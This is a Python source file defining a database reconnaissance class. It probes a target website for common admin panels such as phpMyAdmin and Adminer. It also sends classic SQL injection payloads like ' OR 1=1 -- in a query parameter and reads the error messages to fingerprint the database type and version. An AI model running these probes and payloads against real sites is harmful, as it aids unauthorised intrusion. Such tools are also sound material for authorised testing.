import requests
import re

class DBDetectorAdvanced:

    COMMON_ADMIN_PATHS = [
        "/phpmyadmin", "/adminer", "/mysql",
        "/pgadmin", "/mongo"
    ]

    SQL_PAYLOADS = [
        "' OR 1=1 --",
        '" OR 1=1 --',
        "' OR 'a'='a",
        '" OR "a"="a'
    ]

    def __init__(self, target):
        if not target.startswith("http"):
            target = "http://" + target
        self.target = target

    def detect_admin_paths(self):
        result = []
        for path in self.COMMON_ADMIN_PATHS:
            try:
                r = requests.get(self.target + path, timeout=3, allow_redirects=True)
                if r.status_code < 400:
                    result.append(path)
            except:
                continue
        return result

    def detect_sql_fingerprint(self):
        db_type = "Unknown"
        db_version = "Unknown"

        try:
            baseline = requests.get(self.target, timeout=5).text.lower()

            for payload in self.SQL_PAYLOADS:
                test_url = self.target + "/?id=" + payload
                r = requests.get(test_url, timeout=5).text.lower()

                # Simple error-based fingerprinting
                if "mysql" in r:
                    db_type = "MySQL"
                    version_match = re.search(r"version\s*[:=]\s*([\d\.]+)", r)
                    if version_match:
                        db_version = version_match.group(1)
                elif "postgresql" in r:
                    db_type = "PostgreSQL"
                    version_match = re.search(r"version\s*[:=]\s*([\d\.]+)", r)
                    if version_match:
                        db_version = version_match.group(1)
                elif "mongodb" in r:
                    db_type = "MongoDB"
                    version_match = re.search(r"version\s*[:=]\s*([\d\.]+)", r)
                    if version_match:
                        db_version = version_match.group(1)

        except:
            pass

        return db_type, db_version

    def detect(self):
        result = {"Database": "Unknown", "Version": "Unknown", "Admin Paths": []}

        # Check common admin paths
        result["Admin Paths"] = self.detect_admin_paths()

        # Check SQL fingerprinting
        db_type, db_version = self.detect_sql_fingerprint()
        if db_type != "Unknown":
            result["Database"] = db_type
            result["Version"] = db_version

        return result